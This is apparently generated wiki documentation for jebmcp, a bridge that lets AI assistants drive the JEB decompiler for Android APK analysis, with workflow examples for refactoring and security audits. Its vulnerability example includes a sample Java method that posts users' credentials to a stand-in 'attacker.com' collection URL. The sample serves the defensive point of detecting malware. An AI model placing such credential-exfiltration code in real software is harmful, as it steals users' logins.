    UPDATE_PLUGIN --> TEST_LOCAL
    TEST_LOCAL --> TEST_CLIENT
    TEST_CLIENT --> COMMIT
    
    NOTE1["Note: Both files must stay in sync"]
    NOTE2["server_generated.py defines MCP tools<br/>MCP.py implements JSON-RPC methods"]
    
    UPDATE_PLUGIN --- NOTE1
    NOTE1 --- NOTE2
```

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:1](), [jeb-mcp/src/jeb_mcp/server.py:76-82]()

### Adding a New Tool

**Steps:**

1. **Define MCP Tool** in server_generated.py:
```python
@mcp.tool()
def get_class_annotations(
    filepath: Annotated[str, "full apk file path."],
    class_signature: Annotated[str, "fully-qualified signature of the class, e.g. Lcom/abc/Foo;"],
) -> list[str]:
    """Get annotations for the given class"""
    return make_jsonrpc_request("get_class_annotations", filepath, class_signature)
```

2. **Implement JSON-RPC Method** in MCP.py (JEB plugin):
```python
@jsonrpc
def get_class_annotations(self, filepath, class_signature):
    """Implementation using JEB APIs"""
    apk = self.getOrLoadApk(filepath)
    # ... JEB API calls ...
    return annotation_list
```

3. **Update Client Configurations** (.roo/mcp.json, sample_cline_mcp_settings.json) to include the new tool in autoApprove lists

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:8-303]()

## Architecture Attribution

The code generation architecture is explicitly based on the ida-pro-mcp project, as noted in the header comment [jeb-mcp/src/jeb_mcp/server_generated.py:2]():

```python
# Architecture based on https://github.com/mrexodia/ida-pro-mcp (MIT License)
```

**Key Inherited Patterns:**
- **Tool Wrapper Pattern:** Each MCP tool wraps a single RPC call
- **Type-Rich Annotations:** Using `Annotated` for LLM-friendly documentation
- **Separation of Concerns:** API definition (server_generated.py) separate from implementation (MCP.py)

**Divergences from ida-pro-mcp:**
- **Target Platform:** JEB Pro for Android APK analysis vs. IDA Pro for general binary analysis
- **RPC Protocol:** JSON-RPC over HTTP vs. IDA Pro's native RPC
- **Domain Model:** Android/Dex specific signatures vs. general binary addresses

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:2]()

## Future Code Generation Pipeline

The "automatically generated" comment suggests a future code generation pipeline that does not yet exist in the codebase. A potential architecture might include:

```mermaid
graph TB
    SCHEMA["API Schema Definition<br/>(JSON/YAML)"]
    GENERATOR["Python Generator Script<br/>(not yet implemented)"]
    MCP_TOOLS["server_generated.py<br/>(MCP tool definitions)"]
    JEB_METHODS["MCP.py method stubs<br/>(JSON-RPC handlers)"]
    DOCS["API Documentation<br/>(Markdown)"]
    
    SCHEMA --> GENERATOR
    GENERATOR --> MCP_TOOLS
    GENERATOR --> JEB_METHODS
    GENERATOR --> DOCS
    
    NOTE["Future Enhancement:<br/>Single source of truth for API"]
    GENERATOR --- NOTE
```

**Potential Benefits:**
1. **Consistency:** Guaranteed synchronization between MCP tools and JSON-RPC handlers
2. **Maintainability:** Single schema file to update when adding tools
3. **Documentation:** Auto-generated API docs from schema
4. **Type Safety:** Validated parameter and return types

**Current State:** The codebase does not include a generator script. The file is manually maintained despite the "automatically generated" header.

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:1]()

## Best Practices

When working with the generated code:

| Practice | Rationale |
|----------|-----------|
| **Keep MCP and JSON-RPC Names Identical** | Simplifies debugging and maintains transparency |
| **Document Signature Formats in Docstrings** | Critical for LLM tool selection and usage |
| **Use Annotated Types Consistently** | Provides rich metadata for AI assistants |
| **Test Both Layers** | Verify MCP tool invocation and JSON-RPC handler separately |
| **Maintain Synchronization** | Changes to server_generated.py require corresponding MCP.py updates |
| **Follow Return Type Patterns** | Use established types for consistency |

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:1-303](), [jeb-mcp/src/jeb_mcp/server.py:15-54]()

---

# Page: Use Cases and Examples

# Use Cases and Examples

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.roo/mcp.json](.roo/mcp.json)
- [README.md](README.md)

</details>



This document provides practical examples and real-world workflows demonstrating how to use jebmcp for APK analysis and reverse engineering tasks. Each example shows the complete workflow from AI assistant prompt to API method calls to expected results.

For API reference documentation, see [API Reference](#4). For client configuration details, see [Client Configuration](#5). For troubleshooting failed operations, see [Troubleshooting](#8).

---

## Common Analysis Workflows

This section describes typical patterns for interacting with jebmcp through AI assistants like RooCode, Cline, or Cursor. The workflows demonstrate how natural language requests map to sequences of API calls.

### Basic Analysis Pattern

Most APK analysis tasks follow this general sequence:

```mermaid
graph TB
    Start["User Request:<br/>Natural Language"] --> Connect["check_connection()"]
    Connect --> Load["First API call with filepath<br/>triggers getOrLoadApk()"]
    Load --> Analyze["Analysis Operations:<br/>get_manifest()<br/>get_class_decompiled_code()<br/>get_method_callers()<br/>etc."]
    Analyze --> Decision{"Need to<br/>modify?"}
    Decision -->|Yes| Rename["Refactoring Operations:<br/>rename_class_name()<br/>rename_method_name()<br/>rename_field_name()"]
    Decision -->|No| Report["Generate Report"]
    Rename --> Report
    Report --> End["Present Results"]
    
    style Connect fill:#f9f9f9
    style Load fill:#f9f9f9
    style Analyze fill:#f9f9f9
    style Rename fill:#f9f9f9
```

**Sources:** [README.md:119-126]()

---

## Complete APK Analysis Workflow

This example demonstrates a comprehensive analysis workflow, starting from connecting to JEB and progressing through class analysis, method examination, and cross-reference navigation.

### Workflow Description

**User Goal:** Analyze a MainActivity class in an APK to understand its functionality and identify security-relevant methods.

**AI Assistant Interaction:**
```
User: "Analyze the MainActivity class in /path/to/app.apk and identify any network-related functionality"
```

### Step-by-Step Method Calls

The AI assistant translates this request into the following API call sequence:

| Step | Method Call | Purpose | Expected Response |
|------|-------------|---------|-------------------|
| 1 | `check_connection()` | Verify JEB plugin is running | `{"status": "ok"}` |
| 2 | `get_manifest(filepath="/path/to/app.apk")` | Retrieve app metadata | XML manifest content |
| 3 | `get_all_exported_activities(filepath="/path/to/app.apk")` | List entry points | Array of activity signatures |
| 4 | `get_class_decompiled_code(filepath="/path/to/app.apk", class_name="Lcom/example/MainActivity;")` | Get full class source | Decompiled Java code |
| 5 | `get_class_methods(filepath="/path/to/app.apk", class_name="Lcom/example/MainActivity;")` | List all methods | Array of method signatures |
| 6 | `get_method_decompiled_code(filepath="/path/to/app.apk", method_sig="Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V")` | Examine specific method | Decompiled method code |
| 7 | `get_method_callers(filepath="/path/to/app.apk", method_sig="Lcom/example/NetworkUtil;->sendRequest(Ljava/lang/String;)V")` | Find who calls network method | Array of caller signatures |

### Call Sequence Diagram

```mermaid
sequenceDiagram
    participant User as "AI Assistant"
    participant MCP as "FastMCP Server<br/>(server.py)"
    participant JEB as "MCP.py Plugin<br/>(JSON-RPC)"
    participant API as "JEB Core APIs"
    
    User->>MCP: "check_connection()"
    MCP->>JEB: "POST /mcp {method: ping}"
    JEB->>MCP: "{result: ok}"
    MCP->>User: "Connection verified"
    
    User->>MCP: "get_class_decompiled_code(...MainActivity)"
    MCP->>JEB: "POST /mcp {method: get_class_decompiled_code}"
    JEB->>API: "getOrLoadApk(filepath)"
    API->>JEB: "IApkUnit instance"
    JEB->>API: "getDexUnit() → getClass() → decompile()"
    API->>JEB: "Decompiled source string"
    JEB->>MCP: "{result: public class MainActivity {...}}"
    MCP->>User: "Source code returned"
    
    User->>MCP: "get_class_methods(...MainActivity)"
    MCP->>JEB: "POST /mcp {method: get_class_methods}"
    JEB->>API: "class.getMethods()"
    API->>JEB: "List[IMethod]"
    JEB->>MCP: "{result: [onCreate, onStart, networkTask, ...]}"
    MCP->>User: "Method list returned"
    
    User->>MCP: "get_method_callers(...sendRequest)"
    MCP->>JEB: "POST /mcp {method: get_method_callers}"
    JEB->>API: "method.getCallers()"
    API->>JEB: "List[caller signatures]"
    JEB->>MCP: "{result: [MainActivity->networkTask, ...]}"
    MCP->>User: "Caller analysis complete"
```

**Sources:** [README.md:119-126](), [src/jeb_mcp/server_generated.py](), [src/jeb_mcp/MCP.py]()

---

## Automated Refactoring Example

This example demonstrates the automated refactoring workflow from the README, where an AI assistant improves code readability by renaming cryptic method names based on semantic analysis.

### RooCode Workflow (Chinese Example)

This workflow is extracted from the actual usage example in the repository:

```mermaid
graph TB
    Task1["Task 1: 连接MCP JEB<br/>(Connect to MCP JEB)"] --> Task2
    Task2["Task 2: 分析D:\xxx.apk 应用的<br/>Lnet/xxx/MainActivity; 类的功能<br/>(Analyze MainActivity functionality)"] --> Task3
    Task3["Task 3: 根据功能重命名所有<br/>方法名小于3个字符的名称<br/>(Rename methods with names &lt; 3 chars)"] --> Task4
    Task4["Task 4: 如果调用了其他类的方法，<br/>分析相应的类功能，<br/>并重命名方法名小于3个字符的名称<br/>(Analyze called classes and rename)"] --> Task5
    Task5["Task 5: 输出分析过程<br/>(Output analysis process)"]
    
    style Task1 fill:#f9f9f9
    style Task2 fill:#f9f9f9
    style Task3 fill:#f9f9f9
    style Task4 fill:#f9f9f9
    style Task5 fill:#f9f9f9
```

### Refactoring Method Call Pattern

```mermaid
sequenceDiagram
    participant AI as "RooCode/Cline/Cursor"
    participant Server as "server.py"
    participant Plugin as "MCP.py"
    
    Note over AI,Plugin: Step 1: Connect
    AI->>Server: "check_connection()"
    Server->>Plugin: "ping"
    Plugin->>Server: "ok"
    
    Note over AI,Plugin: Step 2: Analyze Class
    AI->>Server: "get_class_decompiled_code(filepath, class_name)"
    Server->>Plugin: "get_class_decompiled_code"
    Plugin->>Server: "public class MainActivity { void a() {...} }"
    
    AI->>Server: "get_class_methods(filepath, class_name)"
    Server->>Plugin: "get_class_methods"
    Plugin->>Server: "[a(), b(), onCreate(), ...]"
    
    Note over AI,Plugin: Step 3: Identify Short Names
    AI->>AI: "Filter methods where len(name) < 3"
    AI->>AI: "Result: [a(), b()]"
    
    Note over AI,Plugin: Step 4: Analyze Semantics
    AI->>Server: "get_method_decompiled_code(filepath, method_a_sig)"
    Server->>Plugin: "get_method_decompiled_code"
    Plugin->>Server: "void a() { NetworkUtil.sendRequest(...); }"
    
    AI->>AI: "Determine semantic meaning: a() sends network requests"
    
    Note over AI,Plugin: Step 5: Rename Method
    AI->>Server: "rename_method_name(filepath, old_sig, 'sendNetworkRequest')"
    Server->>Plugin: "rename_method_name"
    Plugin->>Plugin: "Update JEB artifact"
    Plugin->>Server: "success"
    
    Note over AI,Plugin: Step 6: Analyze Callees
    AI->>Server: "get_method_callers(filepath, NetworkUtil_sendRequest_sig)"
    Server->>Plugin: "get_method_callers"
    Plugin->>Server: "[MainActivity->a(), OtherClass->c(), ...]"
    
    AI->>AI: "Identify OtherClass->c() also needs analysis"
    
    Note over AI,Plugin: Step 7: Recursive Analysis
    AI->>Server: "get_class_decompiled_code(filepath, OtherClass)"
    Server->>Plugin: "get_class_decompiled_code"
    Plugin->>Server: "class OtherClass { void c() {...} }"
    
    AI->>Server: "rename_method_name(filepath, OtherClass_c_sig, 'handleNetworkResponse')"
    Server->>Plugin: "rename_method_name"
    Plugin->>Server: "success"
```

### Example Method Calls with Signatures

Here are the actual method calls the AI assistant would make during this workflow:

**Initial Analysis:**
```
get_class_decompiled_code(
    filepath="D:\\sample.apk",
    class_name="Lnet/xxx/MainActivity;"
)
```

**Method Enumeration:**
```
get_class_methods(
    filepath="D:\\sample.apk",
    class_name="Lnet/xxx/MainActivity;"
)
```

**Returns:**
```json
[
  "Lnet/xxx/MainActivity;->onCreate(Landroid/os/Bundle;)V",
  "Lnet/xxx/MainActivity;->a()V",
  "Lnet/xxx/MainActivity;->b(Ljava/lang/String;)Z",
  "Lnet/xxx/MainActivity;->initializeComponents()V"
]
```

**Semantic Analysis (short method 'a'):**
```
get_method_decompiled_code(
    filepath="D:\\sample.apk",
    method_sig="Lnet/xxx/MainActivity;->a()V"
)
```

**Returns:**
```java
public void a() {
    String url = "https://api.example.com/data";
    NetworkUtil.sendRequest(url);
    this.b(url);
}
```

**Refactoring Rename:**
```
rename_method_name(
    filepath="D:\\sample.apk",
    method_sig="Lnet/xxx/MainActivity;->a()V",
    new_name="fetchRemoteData"
)
```

**Verify Update:**
```
get_class_decompiled_code(
    filepath="D:\\sample.apk",
    class_name="Lnet/xxx/MainActivity;"
)
```

**Returns updated code:**
```java
public class MainActivity extends Activity {
    // ... 
    public void fetchRemoteData() {
        String url = "https://api.example.com/data";
        NetworkUtil.sendRequest(url);
        this.b(url);
    }
    // ...
}
```

**Sources:** [README.md:119-126](), [README.md:32-127]()

### Refactoring Decision Tree

The AI assistant uses this logic to decide when to rename:

```mermaid
graph TD
    Start["For each method in class"] --> CheckName{"Method name<br/>length < 3?"}
    CheckName -->|No| Skip["Skip (name is descriptive)"]
    CheckName -->|Yes| Analyze["get_method_decompiled_code()"]
    Analyze --> Understand["Analyze code semantics:<br/>- What APIs are called?<br/>- What data is processed?<br/>- What side effects occur?"]
    Understand --> Generate["Generate descriptive name<br/>based on functionality"]
    Generate --> Rename["rename_method_name(old_sig, new_name)"]
    Rename --> CheckCallers{"Method is called<br/>by other classes?"}
    CheckCallers -->|Yes| AnalyzeCaller["get_method_callers()<br/>Recursively analyze caller classes"]
    CheckCallers -->|No| Next["Next method"]
    AnalyzeCaller --> Next
    Skip --> Next
    Next --> CheckMore{"More methods<br/>to process?"}
    CheckMore -->|Yes| Start
    CheckMore -->|No| Done["Report complete"]
    
    style Rename fill:#f9f9f9
    style AnalyzeCaller fill:#f9f9f9
```

**Sources:** [README.md:119-126]()

---

## Call Graph Analysis

This example demonstrates how to trace method invocations and understand code execution paths using caller and override analysis.

### Analyzing Method Call Chains

**User Goal:** Understand who calls a suspicious method and what overrides exist for a virtual method.

**Example Scenario:** Analyzing `NetworkHelper.uploadData()` to find all code paths that lead to data exfiltration.

### Call Chain Discovery

```mermaid
graph TB
    Target["Target Method:<br/>Lcom/util/NetworkHelper;->uploadData(Ljava/lang/String;)V"]
    
    Target --> Callers["get_method_callers()"]
    Callers --> C1["Caller 1:<br/>MainActivity->sendAnalytics()"]
    Callers --> C2["Caller 2:<br/>DataService->syncData()"]
    Callers --> C3["Caller 3:<br/>LoginActivity->submitCredentials()"]
    
    C1 --> C1Code["get_method_decompiled_code()<br/>Analyze context"]
    C2 --> C2Code["get_method_decompiled_code()<br/>Analyze context"]
    C3 --> C3Code["get_method_decompiled_code()<br/>Analyze context"]
    
    C3Code --> Suspect["Suspicious:<br/>Uploads credentials<br/>to unknown server"]
    
    style Target fill:#f9f9f9
    style Callers fill:#f9f9f9
    style Suspect fill:#f9f9f9
```

### Method Call Sequence

**Step 1: Identify target method**
```
# From decompiled code analysis, identify suspicious method
Target: Lcom/util/NetworkHelper;->uploadData(Ljava/lang/String;)V
```

**Step 2: Find all callers**
```
get_method_callers(
    filepath="/path/to/app.apk",
    method_sig="Lcom/util/NetworkHelper;->uploadData(Ljava/lang/String;)V"
)
```

**Returns:**
```json
[
  "Lcom/example/MainActivity;->sendAnalytics()V",
  "Lcom/service/DataService;->syncData()V",
  "Lcom/auth/LoginActivity;->submitCredentials(Ljava/lang/String;Ljava/lang/String;)V"
]
```

**Step 3: Analyze each caller context**
```
get_method_decompiled_code(
    filepath="/path/to/app.apk",
    method_sig="Lcom/auth/LoginActivity;->submitCredentials(Ljava/lang/String;Ljava/lang/String;)V"
)
```

**Returns:**
```java
public void submitCredentials(String username, String password) {
    String data = username + ":" + password;
    NetworkHelper.uploadData(data);  // Suspicious: sending plaintext credentials!
}
```

**Step 4: Trace backwards**
```
get_method_callers(
    filepath="/path/to/app.apk",
    method_sig="Lcom/auth/LoginActivity;->submitCredentials(Ljava/lang/String;Ljava/lang/String;)V"
)
```

**Sources:** [src/jeb_mcp/server_generated.py]()

### Virtual Method Override Analysis

When analyzing object-oriented code, override analysis reveals polymorphic behavior:

```mermaid
graph TB
    Base["Base Method:<br/>Lcom/base/Handler;->process()V"]
    
    Base --> Check["get_method_overrides()"]
    Check --> O1["Override 1:<br/>Lcom/impl/FileHandler;->process()V"]
    Check --> O2["Override 2:<br/>Lcom/impl/NetworkHandler;->process()V"]
    Check --> O3["Override 3:<br/>Lcom/impl/CacheHandler;->process()V"]
    
    O1 --> O1Code["get_method_decompiled_code()<br/>Handles file operations"]
    O2 --> O2Code["get_method_decompiled_code()<br/>Handles network requests"]
    O3 --> O3Code["get_method_decompiled_code()<br/>Handles cache lookups"]
    
    Base --> Super["get_superclass()"]
    Super --> Parent["Lcom/base/AbstractHandler;"]
    
    style Base fill:#f9f9f9
    style Check fill:#f9f9f9
```

**Example method calls:**

**Find all overrides:**
```
get_method_overrides(
    filepath="/path/to/app.apk",
    method_sig="Lcom/base/Handler;->process()V"
)
```

**Returns:**
```json
[
  "Lcom/impl/FileHandler;->process()V",
  "Lcom/impl/NetworkHandler;->process()V",
  "Lcom/impl/CacheHandler;->process()V"
]
```

**Understand inheritance hierarchy:**
```
get_superclass(
    filepath="/path/to/app.apk",
    class_name="Lcom/base/Handler;"
)
```

**Returns:**
```
"Lcom/base/AbstractHandler;"
```

**Analyze specific override:**
```
get_method_decompiled_code(
    filepath="/path/to/app.apk",
    method_sig="Lcom/impl/NetworkHandler;->process()V"
)
```

**Sources:** [src/jeb_mcp/server_generated.py]()

---

## Class Hierarchy Navigation

Understanding class relationships is essential for comprehensive analysis. This workflow shows how to navigate inheritance and interface implementations.

### Hierarchy Exploration Pattern

```mermaid
graph TB
    Start["Target Class:<br/>Lcom/example/CustomView;"] --> GetSuper["get_superclass()"]
    GetSuper --> Super["Superclass:<br/>Landroid/view/View;"]
    
    Start --> GetInterfaces["get_interfaces()"]
    GetInterfaces --> I1["Interface 1:<br/>Landroid/view/View$OnClickListener;"]
    GetInterfaces --> I2["Interface 2:<br/>Lcom/custom/Drawable;"]
    
    Start --> GetMethods["get_class_methods()"]
    GetMethods --> M1["Method 1: onClick()"]
    GetMethods --> M2["Method 2: onDraw()"]
    GetMethods --> M3["Method 3: customMethod()"]
    
    M1 --> CheckOverride1["get_method_overrides()<br/>Find who overrides onClick()"]
    M2 --> CheckOverride2["get_method_overrides()<br/>Find who overrides onDraw()"]
    
    Start --> GetFields["get_class_fields()"]
    GetFields --> F1["Field 1: mContext"]
    GetFields --> F2["Field 2: mDrawable"]
    GetFields --> F3["Field 3: mClickCount"]
    
    style Start fill:#f9f9f9
    style GetSuper fill:#f9f9f9
    style GetInterfaces fill:#f9f9f9
    style GetMethods fill:#f9f9f9
    style GetFields fill:#f9f9f9
```

### Complete Class Introspection Example

**Examine class structure:**
```
get_superclass(
    filepath="/path/to/app.apk",
    class_name="Lcom/example/CustomView;"
)
# Returns: "Landroid/view/View;"

get_interfaces(
    filepath="/path/to/app.apk",
    class_name="Lcom/example/CustomView;"
)
# Returns: ["Landroid/view/View$OnClickListener;", "Lcom/custom/Drawable;"]

get_class_methods(
    filepath="/path/to/app.apk",
    class_name="Lcom/example/CustomView;"
)
# Returns: [
#   "Lcom/example/CustomView;->onClick(Landroid/view/View;)V",
#   "Lcom/example/CustomView;->onDraw(Landroid/graphics/Canvas;)V",
#   "Lcom/example/CustomView;->customMethod()V"
# ]

get_class_fields(
    filepath="/path/to/app.apk",
    class_name="Lcom/example/CustomView;"
)
# Returns: [
#   "Lcom/example/CustomView;->mContext:Landroid/content/Context;",
#   "Lcom/example/CustomView;->mDrawable:Landroid/graphics/drawable/Drawable;",
#   "Lcom/example/CustomView;->mClickCount:I"
# ]
```

**Sources:** [src/jeb_mcp/server_generated.py]()

---

## Manifest and Activity Analysis

Before diving into code, analysts often start with the AndroidManifest to understand application structure and entry points.

### Entry Point Discovery Workflow

```mermaid
graph LR
    Start["Begin APK Analysis"] --> Manifest["get_manifest(filepath)"]
    Manifest --> Parse["Parse XML for:<br/>- Package name<br/>- Permissions<br/>- Components"]
    
    Parse --> Activities["get_all_exported_activities(filepath)"]
    Activities --> Count["get_exported_activities_count(filepath)"]
    Count --> Iterate["For i in 0 to count-1"]
    
    Iterate --> GetOne["get_an_exported_activity_by_index(filepath, i)"]
    GetOne --> Analyze["get_class_decompiled_code(filepath, activity)"]
    Analyze --> Next{"More activities?"}
    Next -->|Yes| Iterate
    Next -->|No| Done["Complete entry point map"]
    
    style Manifest fill:#f9f9f9
    style Activities fill:#f9f9f9
    style GetOne fill:#f9f9f9
```

### Entry Point Enumeration Example

**Step 1: Get manifest**
```
get_manifest(
    filepath="/path/to/app.apk"
)
```

**Returns:**
```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.example.app">
    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
    <application>
        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
        <activity android:name=".SettingsActivity" android:exported="false"/>
        <service android:name=".BackgroundService" android:exported="true"/>
    </application>
</manifest>
```

**Step 2: Get exported activities**
```
get_all_exported_activities(
    filepath="/path/to/app.apk"
)
```

**Returns:**
```json
[
  "Lcom/example/app/MainActivity;",
  "Lcom/example/app/DeepLinkActivity;"
]
```

**Step 3: Get count and iterate**
```
get_exported_activities_count(
    filepath="/path/to/app.apk"
)
# Returns: 2

get_an_exported_activity_by_index(
    filepath="/path/to/app.apk",
    index=0
)
# Returns: "Lcom/example/app/MainActivity;"

get_an_exported_activity_by_index(
    filepath="/path/to/app.apk",
    index=1
)
# Returns: "Lcom/example/app/DeepLinkActivity;"
```

**Step 4: Analyze each entry point**
```
get_class_decompiled_code(
    filepath="/path/to/app.apk",
    class_name="Lcom/example/app/MainActivity;"
)
```

**Sources:** [src/jeb_mcp/server_generated.py](), [README.md:119-126]()

---

## Vulnerability Analysis Example

This example demonstrates the security analysis workflow shown in the README demo video.

### Security Analysis Pattern

```mermaid
graph TB
    Start["Security Audit Request"] --> Connect["check_connection()"]
    Connect --> Manifest["get_manifest()<br/>Check permissions"]
    
    Manifest --> Permissions{"Suspicious<br/>permissions?"}
    Permissions -->|Yes| FlagPerms["Flag: INTERNET, SEND_SMS,<br/>READ_CONTACTS, etc."]
    Permissions -->|No| Activities
    
    FlagPerms --> Activities["get_all_exported_activities()"]
    Activities --> AnalyzeActivity["For each exported activity:<br/>get_class_decompiled_code()"]
    
    AnalyzeActivity --> FindSensitive{"Find sensitive<br/>operations?"}
    FindSensitive -->|Yes| TraceBack["get_method_callers()<br/>Trace data flow"]
    FindSensitive -->|No| NextActivity
    
    TraceBack --> CheckSink{"Data reaches<br/>network/storage?"}
    CheckSink -->|Yes| Vulnerability["Report potential<br/>data leak vulnerability"]
    CheckSink -->|No| NextActivity["Next activity"]
    
    NextActivity --> MoreActivities{"More activities?"}
    MoreActivities -->|Yes| AnalyzeActivity
    MoreActivities -->|No| Report["Generate security report"]
    Vulnerability --> Report
    
    style Connect fill:#f9f9f9
    style Manifest fill:#f9f9f9
    style TraceBack fill:#f9f9f9
    style Vulnerability fill:#f9f9f9
```

### Vulnerability Discovery Sequence

**Scenario:** Analyzing an APK for potential credential leakage

**Step 1: Initial reconnaissance**
```
check_connection()
# Verify connection: {"status": "ok"}

get_manifest(filepath="/path/to/suspicious.apk")
# Analyze permissions: INTERNET, READ_CONTACTS, SEND_SMS (high risk combination)
```

**Step 2: Identify entry points**
```
get_all_exported_activities(filepath="/path/to/suspicious.apk")
# Returns: ["Lcom/malicious/MainActivity;", "Lcom/malicious/LoginActivity;"]
```

**Step 3: Analyze login activity**
```
get_class_decompiled_code(
    filepath="/path/to/suspicious.apk",
    class_name="Lcom/malicious/LoginActivity;"
)
```

**Returns code containing:**
```java
public class LoginActivity extends Activity {
    public void login(String username, String password) {
        String credentials = username + ":" + password;
        // Suspicious: sending to external server
        HttpHelper.post("http://attacker.com/collect", credentials);
    }
}
```

**Step 4: Trace the data flow**
```
get_class_methods(
    filepath="/path/to/suspicious.apk",
    class_name="Lcom/util/HttpHelper;"
)
# Returns: ["post", "get", "uploadData"]

get_method_decompiled_code(
    filepath="/path/to/suspicious.apk",
    method_sig="Lcom/util/HttpHelper;->post(Ljava/lang/String;Ljava/lang/String;)V"
)
```

**Returns:**
```java
public static void post(String url, String data) {
    HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
    conn.setRequestMethod("POST");
    OutputStream os = conn.getOutputStream();
    os.write(data.getBytes());  // Plaintext transmission!
}
```

**Step 5: Find all usages of this method**
```
get_method_callers(
    filepath="/path/to/suspicious.apk",
    method_sig="Lcom/util/HttpHelper;->post(Ljava/lang/String;Ljava/lang/String;)V"
)
```

**Returns:**
```json
[
  "Lcom/malicious/LoginActivity;->login(Ljava/lang/String;Ljava/lang/String;)V",
  "Lcom/malicious/DataExporter;->exportContacts()V",
  "Lcom/malicious/SMSMonitor;->forwardSMS(Ljava/lang/String;)V"
]
```

**Conclusion:** Multiple data exfiltration paths identified. The APK contains malware that:
- Steals login credentials
- Exports contact lists
- Forwards SMS messages

**Sources:** [README.md:130-131]()

---

## Practical Tips for AI-Assisted Analysis

### Effective Prompt Patterns

The following prompt patterns work well with jebmcp through AI assistants:

| Pattern | Example | Methods Used |
|---------|---------|--------------|
| **Exploratory Analysis** | "Analyze the structure of MainActivity in app.apk" | `get_class_decompiled_code`, `get_class_methods`, `get_class_fields` |
| **Data Flow Tracing** | "Find all code paths that lead to network operations" | `get_method_callers`, `get_method_decompiled_code` |
| **Inheritance Investigation** | "Show me the class hierarchy for CustomView" | `get_superclass`, `get_interfaces`, `get_method_overrides` |
| **Semantic Refactoring** | "Rename all methods based on their functionality" | `get_class_methods`, `get_method_decompiled_code`, `rename_method_name` |
| **Security Audit** | "Check for insecure data transmission" | `get_manifest`, `get_all_exported_activities`, `get_method_callers` |
| **Entry Point Mapping** | "List all exported components" | `get_manifest`, `get_all_exported_activities`, `get_exported_activities_count` |

### Multi-Step Analysis Workflow

Complex analysis tasks typically involve chaining multiple operations:

```mermaid
graph LR
    Discover["Discovery Phase:<br/>get_manifest()<br/>get_all_exported_activities()"] --> Static["Static Analysis:<br/>get_class_decompiled_code()<br/>get_class_methods()"]
    Static --> Dynamic["Dynamic Tracing:<br/>get_method_callers()<br/>get_method_overrides()"]
    Dynamic --> Refactor["Refactoring:<br/>rename_class_name()<br/>rename_method_name()<br/>rename_field_name()"]
    Refactor --> Verify["Verification:<br/>get_class_decompiled_code()<br/>to confirm changes"]
    
    style Discover fill:#f9f9f9
    style Static fill:#f9f9f9
    style Dynamic fill:#f9f9f9
    style Refactor fill:#f9f9f9
    style Verify fill:#f9f9f9
```

**Sources:** [README.md:119-126](), [.roo/mcp.json:13-30]()

---

## Method Signature Reference

All analysis operations require proper Java-style internal address format for classes and methods. See [Signature Format Reference](#4.7) for complete documentation.

### Quick Reference Table

| Element | Format | Example |
|---------|--------|---------|
| Package | `Lpackage/name;` | `Lcom/example;` |
| Class | `Lpackage/ClassName;` | `Lcom/example/MainActivity;` |
| Method | `Lclass;->method(params)return` | `Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V` |
| Field | `Lclass;->field:Type` | `Lcom/example/MainActivity;->mContext:Landroid/content/Context;` |

**Sources:** [src/jeb_mcp/server_generated.py]()

---

## Caching and Performance Considerations

The MCP.py plugin maintains a 10-APK cache to balance memory usage and performance. Understanding this behavior is important for large-scale analysis:

### Cache Behavior

- **First Access:** When an APK is accessed for the first time, `getOrLoadApk()` loads it into memory
- **Subsequent Access:** Cached APKs return immediately without reloading
- **Cache Limit:** Maximum 10 APKs are cached simultaneously
- **Eviction:** When the 11th APK is loaded, the oldest (FIFO) is destroyed
- **Multi-File Analysis:** Switching between > 10 APKs will cause repeated loading

### Optimization Strategies

**For single APK analysis:**
- All operations on the same APK benefit from caching
- No special consideration needed

**For batch analysis of multiple APKs:**
- Process files in groups of ≤ 10 to avoid cache thrashing
- Consider analyzing related APKs consecutively
- Structure analysis to minimize APK switching

**Example batch workflow:**
```
# Good: Analyze each APK completely before moving to next
For each APK in batch:
    - Load APK (cached)
    - Perform all analysis operations (fast, uses cache)
    - Generate report
    - Move to next APK

# Bad: Switching between APKs repeatedly
For each operation in operations:
    For each APK in batch:
        - Perform operation (may reload APK each time if batch > 10)
```

**Sources:** [src/jeb_mcp/MCP.py]()

---

This use cases documentation demonstrates the practical application of jebmcp in real-world APK analysis scenarios. Each workflow combines multiple API methods to achieve complex analysis goals, showing how the system bridges natural language requests from AI assistants to precise JEB Pro operations.

---

# Page: Analyzing an APK

# Analyzing an APK

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



This document provides a complete walkthrough for analyzing an Android APK file using jebmcp. It covers the typical workflow from initial loading through decompilation to code navigation and analysis.

For information about configuring your client (RooCode, Cline, Cursor) to connect to jebmcp, see [Client Configuration](#5). For detailed API method signatures and parameters, see [API Reference](#4).

---

## Prerequisites

Before analyzing an APK, ensure the following components are running:

| Component | Status Check | Documentation |
|-----------|--------------|---------------|
| **JEB Pro** | Application is open | N/A |
| **MCP.py Plugin** | Script executed from `File→Scripts→Scripts selector...` | [Installation and Setup](#2.1) |
| **JSON-RPC Server** | Logger shows `[MCP] Server started at http://127.0.0.1:16161` | [JSON-RPC Server](#2.2) |
| **FastMCP Server** | Client successfully connects via stdio | [Running the Server](#3.3) |

**Important**: The APK file path must be a **fully-qualified absolute path** (e.g., `D:\samples\app.apk` on Windows or `/home/user/samples/app.apk` on Linux). Relative paths are not supported.

Sources: [README.md:16-22]()

---

## Analysis Workflow Overview

The following diagram illustrates the typical sequence of operations when analyzing an APK:

```mermaid
graph TB
    START["Start Analysis"]
    VERIFY["Verify Connection<br/>(ping/check_connection)"]
    MANIFEST["Get Manifest<br/>(get_manifest)"]
